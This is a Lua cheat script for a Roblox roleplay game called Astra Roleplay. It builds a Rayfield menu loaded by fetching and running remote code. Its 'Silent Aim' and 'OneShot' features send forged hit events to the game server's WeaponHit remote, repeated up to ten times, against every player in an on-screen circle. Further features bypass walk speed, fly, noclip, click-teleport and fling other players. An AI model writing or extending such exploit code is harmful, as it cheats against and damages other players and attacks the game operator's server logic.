--====================================================
-- ASTRA ROLEPLAY
-- WHITE EDITION V5
--====================================================

local Rayfield = loadstring(
    game:HttpGet("https://sirius.menu/rayfield")
)()

--====================================================
-- SERVICES
--====================================================

local Players = game:GetService("Players")
local UIS = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local Teams = game:GetService("Teams")
local ReplicatedStorage = game:GetService("ReplicatedStorage")

local LocalPlayer = Players.LocalPlayer
local Mouse = LocalPlayer:GetMouse()
local Camera = workspace.CurrentCamera

--====================================================
-- CONFIG
--====================================================

local CONFIG = {

    STAFF_TEAM_NAME = "ST I Staff De astra",

    InfiniteJump = false,

    FlyEnabled = false,
    FlySpeed = 160,

    Noclip = false,

    ClickTP = false,
    VehicleClickTP = false,

    VehicleFly = false,
    VehicleFlySpeed = 90,

    TouchFling = false,
    VoidProtection = false,

    ESPEnabled = false,

    ESPNames = true,
    ESPDistance = true,
    ESPHealth = true,
    ESPTeamName = true,

    ESPHighlight = true,
    ESPOutline = true,
    ESPFill = true,
    ESPSkeleton = true,

    ESPTeamColor = true,
    ESPShowTeammates = true,

    ESPMaxDistance = 1200,
    ESPTextSize = 10,

    ESPTransparency = 0.82,
    ESPOutlineTransparency = 0.05,

    Detector = false,

    Ziguezon = false,
    ZiguezonFOV = 150,
    ZiguezonRGB = false,
    ZiguezonDuplicateTest = false
}

--====================================================
-- WHITE THEME
--====================================================

local AstraWhiteTheme = {

    TextColor = Color3.fromRGB(20, 20, 20),

    Background = Color3.fromRGB(248, 248, 248),
    Topbar = Color3.fromRGB(255, 255, 255),
    Shadow = Color3.fromRGB(210, 210, 210),

    NotificationBackground = Color3.fromRGB(255, 255, 255),
    NotificationActionsBackground = Color3.fromRGB(245, 245, 245),

    TabBackground = Color3.fromRGB(245, 245, 245),
    TabStroke = Color3.fromRGB(225, 225, 225),
    TabBackgroundSelected = Color3.fromRGB(20, 20, 20),

    TabTextColor = Color3.fromRGB(60, 60, 60),
    SelectedTabTextColor = Color3.fromRGB(255, 255, 255),

    ElementBackground = Color3.fromRGB(255, 255, 255),
    ElementBackgroundHover = Color3.fromRGB(245, 245, 245),
    SecondaryElementBackground = Color3.fromRGB(250, 250, 250),

    ElementStroke = Color3.fromRGB(225, 225, 225),
    SecondaryElementStroke = Color3.fromRGB(235, 235, 235),

    SliderBackground = Color3.fromRGB(225, 225, 225),
    SliderProgress = Color3.fromRGB(25, 25, 25),
    SliderStroke = Color3.fromRGB(25, 25, 25),

    ToggleBackground = Color3.fromRGB(225, 225, 225),
    ToggleEnabled = Color3.fromRGB(20, 20, 20),
    ToggleDisabled = Color3.fromRGB(180, 180, 180),

    ToggleEnabledStroke = Color3.fromRGB(0, 0, 0),
    ToggleDisabledStroke = Color3.fromRGB(200, 200, 200),

    ToggleEnabledOuterStroke = Color3.fromRGB(215, 215, 215),
    ToggleDisabledOuterStroke = Color3.fromRGB(220, 220, 220),

    DropdownSelected = Color3.fromRGB(235, 235, 235),
    DropdownUnselected = Color3.fromRGB(255, 255, 255),

    InputBackground = Color3.fromRGB(255, 255, 255),
    InputStroke = Color3.fromRGB(215, 215, 215),

    PlaceholderColor = Color3.fromRGB(135, 135, 135)
}

--====================================================
-- WINDOW
--====================================================

local Window = Rayfield:CreateWindow({
    Name = "ASTRA ROLEPLAY",

    Icon = 0,

    LoadingTitle = "ASTRA ROLEPLAY",
    LoadingSubtitle = "TEL-AVIV MENU",

    ShowText = "ASTRA",

    Theme = AstraWhiteTheme,

    ToggleUIKeybind = Enum.KeyCode.RightShift,

    DisableRayfieldPrompts = false,
    DisableBuildWarnings = false,

    ConfigurationSaving = {
        Enabled = true,
        FolderName = "ASTRA_ROLEPLAY",
        FileName = "ASTRA_WHITE"
    },

    Discord = {
        Enabled = false,
        Invite = "",
        RememberJoins = false
    },

    KeySystem = false
})

--====================================================
-- TABS
--====================================================

local MainTab = Window:CreateTab("Home", "home")
local MovementTab = Window:CreateTab("Movement", "move")
local TeleportTab = Window:CreateTab("Teleport", "map-pin")
local VehicleTab = Window:CreateTab("Vehicle", "car")
local OnlineTab = Window:CreateTab("Online", "users")
local ESPTab = Window:CreateTab("ESP", "eye")
local WeaponTab = Window:CreateTab("Weapon", "crosshair")
local ExploitTab = Window:CreateTab("Exploit", "skull")

--====================================================
-- NOTIFY
--====================================================

local function Notify(title, content)

    Rayfield:Notify({
        Title = title,
        Content = content,
        Duration = 3
    })

end

--====================================================
-- KILL NOTIFICATION
-- DODOBB / FAITDODOLEBB / ZIGUEZON
-- Les notifications passent une par une avec un slide.
--====================================================

local TweenService = game:GetService("TweenService")

local KillWatchers = {}
local KillQueue = {}
local KillQueueRunning = false

local function PlayKillNotification(playerName)
    local playerGui = LocalPlayer:WaitForChild("PlayerGui")

    local oldGui = playerGui:FindFirstChild("ASTRA_KILL_NOTIFICATION")
    if oldGui then
        oldGui:Destroy()
    end

    local gui = Instance.new("ScreenGui")
    gui.Name = "ASTRA_KILL_NOTIFICATION"
    gui.ResetOnSpawn = false
    gui.IgnoreGuiInset = true
    gui.DisplayOrder = 999999
    gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
    gui.Parent = playerGui

    local holder = Instance.new("Frame")
    holder.Name = "Holder"
    holder.AnchorPoint = Vector2.new(0.5, 1)
    holder.Position = UDim2.new(0.5, 0, 0.82, 0)
    holder.Size = UDim2.new(0, 430, 0, 64)
    holder.BackgroundTransparency = 1
    holder.BorderSizePixel = 0
    holder.Parent = gui

    local playerText = Instance.new("TextLabel")
    playerText.Name = "PlayerText"
    playerText.Position = UDim2.new(0, 0, 0, 0)
    playerText.Size = UDim2.new(1, 0, 0, 31)
    playerText.BackgroundTransparency = 1
    playerText.BorderSizePixel = 0
    playerText.Text = "PLAYER : " .. tostring(playerName)
    playerText.TextColor3 = Color3.fromRGB(232, 232, 205)
    playerText.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
    playerText.TextStrokeTransparency = 0.15
    playerText.Font = Enum.Font.GothamBold
    playerText.TextSize = 20
    playerText.TextXAlignment = Enum.TextXAlignment.Center
    playerText.TextYAlignment = Enum.TextYAlignment.Center
    playerText.Parent = holder

    local killedText = Instance.new("TextLabel")
    killedText.Name = "KilledText"
    killedText.Position = UDim2.new(0, 0, 0, 29)
    killedText.Size = UDim2.new(1, 0, 0, 30)
    killedText.BackgroundTransparency = 1
    killedText.BorderSizePixel = 0
    killedText.Text = "Killed"
    killedText.TextColor3 = Color3.fromRGB(225, 25, 25)
    killedText.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
    killedText.TextStrokeTransparency = 0.1
    killedText.Font = Enum.Font.GothamBold
    killedText.TextSize = 20
    killedText.TextXAlignment = Enum.TextXAlignment.Center
    killedText.TextYAlignment = Enum.TextYAlignment.Center
    killedText.Parent = holder

    -- Apparition : le texte descend légèrement vers sa position finale.
    local slideIn = TweenService:Create(
        holder,
        TweenInfo.new(0.22, Enum.EasingStyle.Quart, Enum.EasingDirection.Out),
        {Position = UDim2.new(0.5, 0, 0.89, 0)}
    )

    slideIn:Play()
    slideIn.Completed:Wait()

    task.wait(1.15)

    -- Sortie : il continue à glisser vers le bas en disparaissant.
    local slideOut = TweenService:Create(
        holder,
        TweenInfo.new(0.28, Enum.EasingStyle.Quart, Enum.EasingDirection.In),
        {Position = UDim2.new(0.5, 0, 0.94, 0)}
    )

    local fadePlayer = TweenService:Create(
        playerText,
        TweenInfo.new(0.28),
        {
            TextTransparency = 1,
            TextStrokeTransparency = 1
        }
    )

    local fadeKilled = TweenService:Create(
        killedText,
        TweenInfo.new(0.28),
        {
            TextTransparency = 1,
            TextStrokeTransparency = 1
        }
    )

    slideOut:Play()
    fadePlayer:Play()
    fadeKilled:Play()
    slideOut.Completed:Wait()

    if gui and gui.Parent then
        gui:Destroy()
    end
end

local function ProcessKillQueue()
    if KillQueueRunning then
        return
    end

    KillQueueRunning = true

    task.spawn(function()
        while #KillQueue > 0 do
            local playerName = table.remove(KillQueue, 1)
            PlayKillNotification(playerName)
            task.wait(0.08)
        end

        KillQueueRunning = false
    end)
end

local function ShowKillNotification(playerName)
    table.insert(KillQueue, tostring(playerName))
    ProcessKillQueue()
end

local function WatchTargetDeath(player, humanoid)
    if not player or not humanoid then
        return
    end

    if humanoid.Health <= 0 then
        ShowKillNotification(player.Name)
        return
    end

    -- Évite plusieurs connexions sur le même Humanoid.
    if KillWatchers[humanoid] then
        return
    end

    local connection

    connection = humanoid.Died:Connect(function()
        if connection then
            connection:Disconnect()
        end

        KillWatchers[humanoid] = nil
        ShowKillNotification(player.Name)
    end)

    KillWatchers[humanoid] = connection
end

Notify(
    "ASTRA ROLEPLAY",
    "FOCUS ON TOP"
)

--====================================================
-- CHARACTER HELPERS
--====================================================

local function getCharacter()
    return LocalPlayer.Character
end

local function getHumanoid()

    local character = getCharacter()

    if not character then
        return nil
    end

    return character:FindFirstChildOfClass("Humanoid")
end

local function getRoot()

    local character = getCharacter()

    if not character then
        return nil
    end

    return character:FindFirstChild("HumanoidRootPart")
end


--====================================================
-- WEAPON • ZIGUEZON
--====================================================

WeaponTab:CreateSection("SilentAim")

local ZiguezonCircle = Drawing.new("Circle")
ZiguezonCircle.Visible = false
ZiguezonCircle.Filled = false
ZiguezonCircle.Thickness = 2
ZiguezonCircle.NumSides = 96
ZiguezonCircle.Radius = CONFIG.ZiguezonFOV
ZiguezonCircle.Transparency = 1
ZiguezonCircle.Color = Color3.fromRGB(255, 255, 255)

local ZiguezonHue = 0

local function GetScreenCenter()
    local camera = workspace.CurrentCamera

    if not camera then
        return Vector2.new(0, 0)
    end

    return Vector2.new(
        camera.ViewportSize.X / 2,
        camera.ViewportSize.Y / 2
    )
end

local function UpdateZiguezonCircle(deltaTime)
    if not ZiguezonCircle then
        return
    end

    ZiguezonCircle.Visible = CONFIG.Ziguezon
    ZiguezonCircle.Radius = CONFIG.ZiguezonFOV
    ZiguezonCircle.Position = GetScreenCenter()

    if CONFIG.ZiguezonRGB then
        ZiguezonHue = (ZiguezonHue + deltaTime * 0.18) % 1
        ZiguezonCircle.Color = Color3.fromHSV(ZiguezonHue, 1, 1)
    else
        ZiguezonCircle.Color = Color3.fromRGB(255, 255, 255)
    end
end

RunService.RenderStepped:Connect(UpdateZiguezonCircle)

WeaponTab:CreateToggle({
    Name = "Silent Aim",
    CurrentValue = false,
    Flag = "AstraZiguezon",

    Callback = function(Value)
        CONFIG.Ziguezon = Value
        ZiguezonCircle.Visible = Value

        Notify(
            "Silent Aim",
            Value and "Enabled" or "Disabled"
        )
    end
})

WeaponTab:CreateToggle({
    Name = "RGB Circle",
    CurrentValue = false,
    Flag = "AstraZiguezonRGB",

    Callback = function(Value)
        CONFIG.ZiguezonRGB = Value

        if not Value then
            ZiguezonCircle.Color = Color3.fromRGB(255, 255, 255)
        end
    end
})

WeaponTab:CreateToggle({
    Name = "OneShot",
    CurrentValue = false,
    Flag = "AstraZiguezonDuplicateTest",

    Callback = function(Value)
        CONFIG.ZiguezonDuplicateTest = Value

        Notify(
            "OneShot",
            Value and "Enabled " or "Disabled "
        )
    end
})

WeaponTab:CreateSlider({
    Name = "FOV Circle",
    Range = {25, 600},
    Increment = 5,
    Suffix = " px",
    CurrentValue = CONFIG.ZiguezonFOV,
    Flag = "AstraZiguezonFOV",

    Callback = function(Value)
        CONFIG.ZiguezonFOV = Value
        ZiguezonCircle.Radius = Value
    end
})
local function GetEquippedWeapon()
    local character = getCharacter()

    if character then
        for _, object in ipairs(character:GetChildren()) do
            if object:IsA("Tool") then
                return object
            end
        end
    end

    local backpack = LocalPlayer:FindFirstChild("Backpack")

    if backpack then
        local ak = backpack:FindFirstChild("AK-47")
        if ak and ak:IsA("Tool") then
            return ak
        end
    end

    return nil
end

local function GetZiguezonTargets()
    local targets = {}
    local camera = workspace.CurrentCamera

    if not camera then
        return targets
    end

    local screenCenter = GetScreenCenter()

    for _, player in ipairs(Players:GetPlayers()) do
        if player ~= LocalPlayer then
            local character = player.Character
            local humanoid = character
                and character:FindFirstChildOfClass("Humanoid")

            local targetPart = character and (
                character:FindFirstChild("UpperTorso")
                or character:FindFirstChild("Torso")
                or character:FindFirstChild("HumanoidRootPart")
            )

            if humanoid
                and humanoid.Health > 0
                and targetPart
                and targetPart:IsA("BasePart") then

                local screenPoint, onScreen =
                    camera:WorldToViewportPoint(targetPart.Position)

                if onScreen and screenPoint.Z > 0 then
                    local target2D = Vector2.new(
                        screenPoint.X,
                        screenPoint.Y
                    )

                    if (target2D - screenCenter).Magnitude
                        <= CONFIG.ZiguezonFOV then

                        table.insert(targets, {
                            Player = player,
                            Character = character,
                            Humanoid = humanoid,
                            Part = targetPart
                        })
                    end
                end
            end
        end
    end

    return targets
end

local function FireZiguezon()
    if not CONFIG.Ziguezon then
        return
    end

    local weapon = GetEquippedWeapon()

    -- Ne déclenche ZIGUEZON que lorsqu'un Tool est réellement équipé.
    if not weapon or weapon.Parent ~= getCharacter() then
        return
    end

    local weaponsSystem = ReplicatedStorage:FindFirstChild("WeaponsSystem")
    local network = weaponsSystem and weaponsSystem:FindFirstChild("Network")
    local event = network and network:FindFirstChild("WeaponHit")

    if not event or not event:IsA("RemoteEvent") then
        return
    end

    local originPart = getRoot()
    local origin = originPart and originPart.Position
        or workspace.CurrentCamera.CFrame.Position

    for _, target in ipairs(GetZiguezonTargets()) do
        local hitPosition = target.Part.Position
        local delta = hitPosition - origin
        local distance = delta.Magnitude
        local normal = distance > 0
            and -delta.Unit
            or Vector3.new(0, 1, 0)

        -- Arme aussi la notification de kill pour les cibles ZIGUEZON.
        WatchTargetDeath(target.Player, target.Humanoid)

        pcall(function()
            local RemoteCalls =
                CONFIG.ZiguezonDuplicateTest and 10 or 1

            for i = 1, RemoteCalls do
                event:FireServer(
                    weapon,
                    {
                        p = hitPosition,
                        pid = 1,
                        part = target.Part,
                        d = distance,
                        maxDist = distance,
                        h = target.Humanoid,
                        m = target.Part.Material,
                        sid = 1,
                        t = 1,
                        n = normal
                    }
                )
            end
        end)
    end
end

local HoldingLeftClick = false

UIS.InputBegan:Connect(function(input, gameProcessed)
    if gameProcessed then
        return
    end

    if input.UserInputType == Enum.UserInputType.MouseButton1 then
        HoldingLeftClick = true
    end
end)

UIS.InputEnded:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseButton1 then
        HoldingLeftClick = false
    end
end)

task.spawn(function()
    while true do
        if CONFIG.Ziguezon and HoldingLeftClick then
            FireZiguezon()
        end

        task.wait(0.05)
    end
end)

--====================================================
-- BASE MOVEMENT VALUES
--====================================================

local BaseWalkSpeed = 16
local BaseJumpPower = 50
local BaseJumpHeight = 7.2
local BaseUseJumpPower = true

local CurrentWalkSpeed = 16
local CurrentJumpPower = 50

local function CaptureBaseMovementValues()
    local humanoid = getHumanoid()

    if not humanoid then
        return
    end

    BaseWalkSpeed = humanoid.WalkSpeed
    BaseJumpPower = humanoid.JumpPower
    BaseJumpHeight = humanoid.JumpHeight
    BaseUseJumpPower = humanoid.UseJumpPower

    CurrentWalkSpeed = BaseWalkSpeed
    CurrentJumpPower = BaseJumpPower
end

do
    local character = LocalPlayer.Character or LocalPlayer.CharacterAdded:Wait()
    character:WaitForChild("Humanoid")
    task.wait(0.1)
    CaptureBaseMovementValues()
end

--====================================================
-- HOME
--====================================================

MainTab:CreateSection("ASTRA ROLEPLAY")
MainTab:CreateLabel("Right Shift • Open / Close")

MainTab:CreateSection("Player")

--====================================================
-- INFINITE JUMP
--====================================================

MainTab:CreateToggle({

    Name = "Infinite Jump",
    CurrentValue = false,
    Flag = "AstraInfiniteJump",

    Callback = function(Value)
        CONFIG.InfiniteJump = Value
    end
})

UIS.JumpRequest:Connect(function()

    if not CONFIG.InfiniteJump then
        return
    end

    local humanoid = getHumanoid()

    if humanoid then
        humanoid:ChangeState(
            Enum.HumanoidStateType.Jumping
        )
    end

end)

--====================================================
-- WALK SPEED BYPASS
--====================================================

local WalkSpeedSlider
local WalkSpeedEnabled = false

-- CurrentWalkSpeed existe déjà plus haut

local function ApplyWalkSpeed(deltaTime)
    local humanoid = getHumanoid()
    local root = getRoot()

    if not humanoid or not root then
        return
    end

    if humanoid.Health <= 0 then
        return
    end

    if CONFIG.FlyEnabled then
        return
    end

    local direction = humanoid.MoveDirection

    -- Valeur normale pour laisser l'animation /
    -- le système de marche du jeu fonctionner
    if CurrentWalkSpeed >= BaseWalkSpeed then
        humanoid.WalkSpeed = BaseWalkSpeed
    else
        humanoid.WalkSpeed = CurrentWalkSpeed
    end

    if not WalkSpeedEnabled then
        return
    end

    if direction.Magnitude <= 0 then
        return
    end

    -- Seulement la vitesse supplémentaire.
    -- Exemple :
    -- base = 16
    -- slider = 100
    -- supplément = 84 studs/s
    local extraSpeed =
        math.max(
            CurrentWalkSpeed - BaseWalkSpeed,
            0
        )

    if extraSpeed <= 0 then
        return
    end

    -- Déplacement direct, donc le contrôleur qui
    -- remet la velocity au sol ne l'annule pas.
    local offset =
        direction.Unit
        * extraSpeed
        * deltaTime

    root.CFrame =
        root.CFrame
        + offset
end

--====================================================
-- SPEED LOOP
--====================================================

RunService.RenderStepped:Connect(function(deltaTime)

    if not WalkSpeedEnabled then
        return
    end

    ApplyWalkSpeed(deltaTime)

end)

--====================================================
-- SLIDER
--====================================================

WalkSpeedSlider = MainTab:CreateSlider({

    Name = "Walk Speed",

    Range = {0, 500},
    Increment = 1,
    Suffix = " studs/s",

    CurrentValue = BaseWalkSpeed,

    Flag = "AstraWalkSpeed",

    Callback = function(Value)

        CurrentWalkSpeed = Value
        WalkSpeedEnabled = true

        local humanoid = getHumanoid()

        if humanoid then

            if Value <= BaseWalkSpeed then
                humanoid.WalkSpeed = Value
            else
                humanoid.WalkSpeed = BaseWalkSpeed
            end

        end

    end
})

--====================================================
-- RESET
--====================================================

MainTab:CreateButton({

    Name = "Reset Walk Speed",

    Callback = function()

        WalkSpeedEnabled = false
        CurrentWalkSpeed = BaseWalkSpeed

        local humanoid = getHumanoid()

        if humanoid then
            humanoid.WalkSpeed = BaseWalkSpeed
        end

        if WalkSpeedSlider
            and WalkSpeedSlider.Set then

            pcall(function()
                WalkSpeedSlider:Set(BaseWalkSpeed)
            end)

        end

        -- Set peut rappeler le Callback
        WalkSpeedEnabled = false

        Notify(
            "Walk Speed",
            "Reset → " .. tostring(BaseWalkSpeed)
        )

    end
})

--====================================================
-- RESPAWN
--====================================================

LocalPlayer.CharacterAdded:Connect(function(character)

    character:WaitForChild("Humanoid")
    character:WaitForChild("HumanoidRootPart")

    task.wait(0.3)

    if WalkSpeedEnabled then

        local humanoid = getHumanoid()

        if humanoid then
            humanoid.WalkSpeed =
                math.min(
                    CurrentWalkSpeed,
                    BaseWalkSpeed
                )
        end

    end

end)
--====================================================
-- JUMP POWER
--====================================================

local JumpPowerSlider

JumpPowerSlider = MainTab:CreateSlider({
    Name = "Jump Power",
    Range = {0, 500},
    Increment = 1,
    Suffix = " power",
    CurrentValue = BaseJumpPower,
    Flag = "AstraJumpPower",

    Callback = function(Value)
        CurrentJumpPower = Value

        local humanoid = getHumanoid()
        if humanoid then
            humanoid.UseJumpPower = true
            humanoid.JumpPower = Value
        end
    end
})

MainTab:CreateButton({
    Name = "Reset Jump Power",

    Callback = function()
        local humanoid = getHumanoid()

        CurrentJumpPower = BaseJumpPower

        if humanoid then
            humanoid.UseJumpPower = BaseUseJumpPower
            humanoid.JumpPower = BaseJumpPower
            humanoid.JumpHeight = BaseJumpHeight
        end

        if JumpPowerSlider and JumpPowerSlider.Set then
            pcall(function()
                JumpPowerSlider:Set(BaseJumpPower)
            end)
        end

        Notify("Jump Power", "Reset → " .. tostring(BaseJumpPower))
    end
})

--====================================================
-- FLY
--====================================================


--====================================================
-- SELF OPTIONS
--====================================================

MovementTab:CreateSection("Flight")

local FlyVelocity = nil
local FlyGyro = nil

local function DisableFly()

    CONFIG.FlyEnabled = false

    if FlyVelocity then
        FlyVelocity:Destroy()
        FlyVelocity = nil
    end

    if FlyGyro then
        FlyGyro:Destroy()
        FlyGyro = nil
    end

    local humanoid = getHumanoid()

    if humanoid then
        humanoid.PlatformStand = false
    end

end

local function EnableFly()

    local root = getRoot()
    local humanoid = getHumanoid()

    if not root or not humanoid then
        return
    end

    DisableFly()

    CONFIG.FlyEnabled = true
    humanoid.PlatformStand = true

    FlyVelocity = Instance.new("BodyVelocity")
    FlyVelocity.Name = "ASTRA_FLY_VELOCITY"

    FlyVelocity.MaxForce = Vector3.new(
        math.huge,
        math.huge,
        math.huge
    )

    FlyVelocity.P = 10000
    FlyVelocity.Velocity = Vector3.zero
    FlyVelocity.Parent = root

    FlyGyro = Instance.new("BodyGyro")
    FlyGyro.Name = "ASTRA_FLY_GYRO"

    FlyGyro.MaxTorque = Vector3.new(
        math.huge,
        math.huge,
        math.huge
    )

    FlyGyro.P = 100000
    FlyGyro.D = 100
    FlyGyro.CFrame = root.CFrame
    FlyGyro.Parent = root

end

local FlyToggle
local FlyToggleSyncing = false

local function SetFlyState(enabled, syncUI)
    if enabled then
        EnableFly()
    else
        DisableFly()
    end

    if syncUI and FlyToggle and FlyToggle.Set then
        FlyToggleSyncing = true
        pcall(function()
            FlyToggle:Set(enabled)
        end)
        FlyToggleSyncing = false
    end
end

FlyToggle = MovementTab:CreateToggle({
    Name = "Fly",
    CurrentValue = false,
    Flag = "AstraFly",

    Callback = function(Value)
        if FlyToggleSyncing then
            return
        end

        SetFlyState(Value, false)
    end
})

MovementTab:CreateSlider({

    Name = "Fly Speed",

    Range = {10, 500},
    Increment = 5,
    Suffix = " studs/s",

    CurrentValue = 125,

    Flag = "AstraFlySpeed",

    Callback = function(Value)
        CONFIG.FlySpeed = Value
    end
})

RunService.RenderStepped:Connect(function()

    if not CONFIG.FlyEnabled then
        return
    end

    Camera = workspace.CurrentCamera

    local root = getRoot()

    if not root
        or not Camera
        or not FlyVelocity
        or not FlyGyro then
        return
    end

    local direction = Vector3.zero

    if UIS:IsKeyDown(Enum.KeyCode.W) then
        direction += Camera.CFrame.LookVector
    end

    if UIS:IsKeyDown(Enum.KeyCode.S) then
        direction -= Camera.CFrame.LookVector
    end

    if UIS:IsKeyDown(Enum.KeyCode.A) then
        direction -= Camera.CFrame.RightVector
    end

    if UIS:IsKeyDown(Enum.KeyCode.D) then
        direction += Camera.CFrame.RightVector
    end

    if UIS:IsKeyDown(Enum.KeyCode.Space) then
        direction += Vector3.new(0, 1, 0)
    end

    if UIS:IsKeyDown(Enum.KeyCode.LeftShift) then
        direction -= Vector3.new(0, 1, 0)
    end

    if direction.Magnitude > 0 then
        direction = direction.Unit
    end

    FlyVelocity.Velocity =
        direction * CONFIG.FlySpeed

    FlyGyro.CFrame =
        CFrame.lookAt(
            root.Position,
            root.Position + Camera.CFrame.LookVector
        )

end)

--====================================================
-- NOCLIP
--====================================================

MovementTab:CreateSection("Collision")

local OldCollision = {}

MovementTab:CreateToggle({

    Name = "Noclip",

    CurrentValue = false,

    Flag = "AstraNoclip",

    Callback = function(Value)

        CONFIG.Noclip = Value

        if not Value then

            for part, state in pairs(OldCollision) do

                if part and part.Parent then
                    part.CanCollide = state
                end

            end

            table.clear(OldCollision)

        end

    end
})

RunService.Stepped:Connect(function()

    if not CONFIG.Noclip then
        return
    end

    local character = getCharacter()

    if not character then
        return
    end

    for _, object in ipairs(character:GetDescendants()) do

        if object:IsA("BasePart") then

            if OldCollision[object] == nil then
                OldCollision[object] = object.CanCollide
            end

            object.CanCollide = false

        end

    end

end)

--====================================================
-- TOUCH FLING
--====================================================

local touchFlingActive = false

local savedFallenPartsDestroyHeight =
    workspace.FallenPartsDestroyHeight

local function SetVoidProtection(enabled)

    if enabled then
        workspace.FallenPartsDestroyHeight = 0 / 0
    else
        workspace.FallenPartsDestroyHeight =
            savedFallenPartsDestroyHeight
    end

end

local function StartTouchFling()

    if touchFlingActive then
        return
    end

    touchFlingActive = true
    CONFIG.TouchFling = true

    SetVoidProtection(true)

    task.spawn(function()

        while touchFlingActive do

            if not CONFIG.FlyEnabled then

                pcall(function()

                    local root = getRoot()

                    if root then

                        local oldVelocity =
                            root.AssemblyLinearVelocity

                        root.AssemblyLinearVelocity =
                            Vector3.new(
                                math.random(-150, 150),
                                -25000,
                                math.random(-150, 150)
                            )

                        RunService.RenderStepped:Wait()

                        if root and root.Parent then
                            root.AssemblyLinearVelocity =
                                oldVelocity
                        end

                    end

                end)

            end

            RunService.Heartbeat:Wait()

        end

        if not CONFIG.VoidProtection then
            SetVoidProtection(false)
        end

    end)

end

local function StopTouchFling()

    touchFlingActive = false
    CONFIG.TouchFling = false

    if not CONFIG.VoidProtection then
        SetVoidProtection(false)
    end

end

--====================================================
-- TOUCH FLING UI → MOVEMENT
--====================================================

MovementTab:CreateSection("Touch Fling")

MovementTab:CreateToggle({

    Name = "Touch Fling",

    CurrentValue = false,

    Flag = "AstraTouchFling",

    Callback = function(Value)

        if Value then

            StartTouchFling()

            Notify(
                "Touch Fling",
                "Enabled"
            )

        else

            StopTouchFling()

            Notify(
                "Touch Fling",
                "Disabled"
            )

        end

    end
})

MovementTab:CreateToggle({

    Name = "Void Protection",

    CurrentValue = false,

    Flag = "AstraVoidProtection",

    Callback = function(Value)

        CONFIG.VoidProtection = Value

        if Value then

            SetVoidProtection(true)

        elseif not touchFlingActive then

            SetVoidProtection(false)

        end

    end
})

--====================================================
-- CLICK TP
--====================================================

TeleportTab:CreateSection("Click Teleport")

TeleportTab:CreateToggle({

    Name = "Click TP",

    CurrentValue = false,

    Flag = "AstraClickTP",

    Callback = function(Value)

        CONFIG.ClickTP = Value

        if Value then

            CONFIG.VehicleClickTP = false

            Notify(
                "Click TP",
                "ON • Left Click"
            )

        else

            Notify(
                "Click TP",
                "OFF"
            )

        end

    end
})

TeleportTab:CreateLabel(
    "Enable → Left Click"
)

-- Téléporte directement au clic quand Click TP est activé.
-- Aucun ALT / CTRL / SHIFT requis.
Mouse.Button1Down:Connect(function()

    if not CONFIG.ClickTP then
        return
    end

    local root = getRoot()

    if not root or not Mouse.Hit then
        return
    end

    local hitPosition = Mouse.Hit.Position

    -- Conserve l'orientation actuelle du personnage.
    local rotation =
        root.CFrame - root.CFrame.Position

    root.CFrame =
        CFrame.new(
            hitPosition + Vector3.new(0, 3, 0)
        ) * rotation

end)

--====================================================
-- VEHICLE HELPERS
--====================================================

local function getVehicleSeat()

    local humanoid = getHumanoid()

    if not humanoid then
        return nil
    end

    local seat = humanoid.SeatPart

    if seat and seat:IsA("BasePart") then
        return seat
    end

    return nil
end

local function getVehicle()

    local seat = getVehicleSeat()

    if not seat then
        return nil
    end

    return seat:FindFirstAncestorOfClass("Model")
end

--====================================================
-- VEHICLE FLY
--====================================================

VehicleTab:CreateSection("Vehicle Flight")

local VehicleFlyToggle
local VehicleFlyToggleSyncing = false

local function SetVehicleFlyState(enabled, syncUI)
    CONFIG.VehicleFly = enabled

    if not enabled then
        local seat = getVehicleSeat()
        if seat then
            seat.AssemblyLinearVelocity = Vector3.zero
        end
    end

    if syncUI and VehicleFlyToggle and VehicleFlyToggle.Set then
        VehicleFlyToggleSyncing = true
        pcall(function()
            VehicleFlyToggle:Set(enabled)
        end)
        VehicleFlyToggleSyncing = false
    end
end

VehicleFlyToggle = VehicleTab:CreateToggle({
    Name = "Vehicle Fly",
    CurrentValue = false,
    Flag = "AstraVehicleFly",

    Callback = function(Value)
        if VehicleFlyToggleSyncing then
            return
        end

        SetVehicleFlyState(Value, false)
    end
})

VehicleTab:CreateSlider({

    Name = "Vehicle Fly Speed",

    Range = {10, 500},
    Increment = 5,
    Suffix = " studs/s",

    CurrentValue = 90,

    Flag = "AstraVehicleFlySpeed",

    Callback = function(Value)
        CONFIG.VehicleFlySpeed = Value
    end
})

RunService.RenderStepped:Connect(function()

    if not CONFIG.VehicleFly then
        return
    end

    Camera = workspace.CurrentCamera

    local seat = getVehicleSeat()

    if not seat or not Camera then
        return
    end

    local direction = Vector3.zero

    if UIS:IsKeyDown(Enum.KeyCode.W) then
        direction += Camera.CFrame.LookVector
    end

    if UIS:IsKeyDown(Enum.KeyCode.S) then
        direction -= Camera.CFrame.LookVector
    end

    if UIS:IsKeyDown(Enum.KeyCode.A) then
        direction -= Camera.CFrame.RightVector
    end

    if UIS:IsKeyDown(Enum.KeyCode.D) then
        direction += Camera.CFrame.RightVector
    end

    if UIS:IsKeyDown(Enum.KeyCode.Space) then
        direction += Vector3.new(0, 1, 0)
    end

    if UIS:IsKeyDown(Enum.KeyCode.LeftShift) then
        direction -= Vector3.new(0, 1, 0)
    end

    if direction.Magnitude > 0 then

        seat.AssemblyLinearVelocity =
            direction.Unit *
            CONFIG.VehicleFlySpeed

    else

        seat.AssemblyLinearVelocity =
            Vector3.zero

    end

end)

--====================================================
-- ASTRA KEYBINDS
--====================================================

local KeybindDebounce = {
    Fly = false,
    VehicleFly = false
}

UIS.InputBegan:Connect(function(Input, GameProcessed)
    if GameProcessed or UIS:GetFocusedTextBox() then
        return
    end

    if Input.KeyCode == Enum.KeyCode.LeftControl then
        if KeybindDebounce.Fly then
            return
        end

        KeybindDebounce.Fly = true
        local newState = not CONFIG.FlyEnabled
        SetFlyState(newState, true)
        Notify("Fly", newState and "Enabled" or "Disabled")

        task.delay(0.15, function()
            KeybindDebounce.Fly = false
        end)

        return
    end

    if Input.KeyCode == Enum.KeyCode.RightControl then
        if KeybindDebounce.VehicleFly then
            return
        end

        KeybindDebounce.VehicleFly = true
        local newState = not CONFIG.VehicleFly
        SetVehicleFlyState(newState, true)
        Notify("Vehicle Fly", newState and "Enabled" or "Disabled")

        task.delay(0.15, function()
            KeybindDebounce.VehicleFly = false
        end)
    end
end)


--====================================================
-- ONLINE
--====================================================

OnlineTab:CreateSection("Online Options")

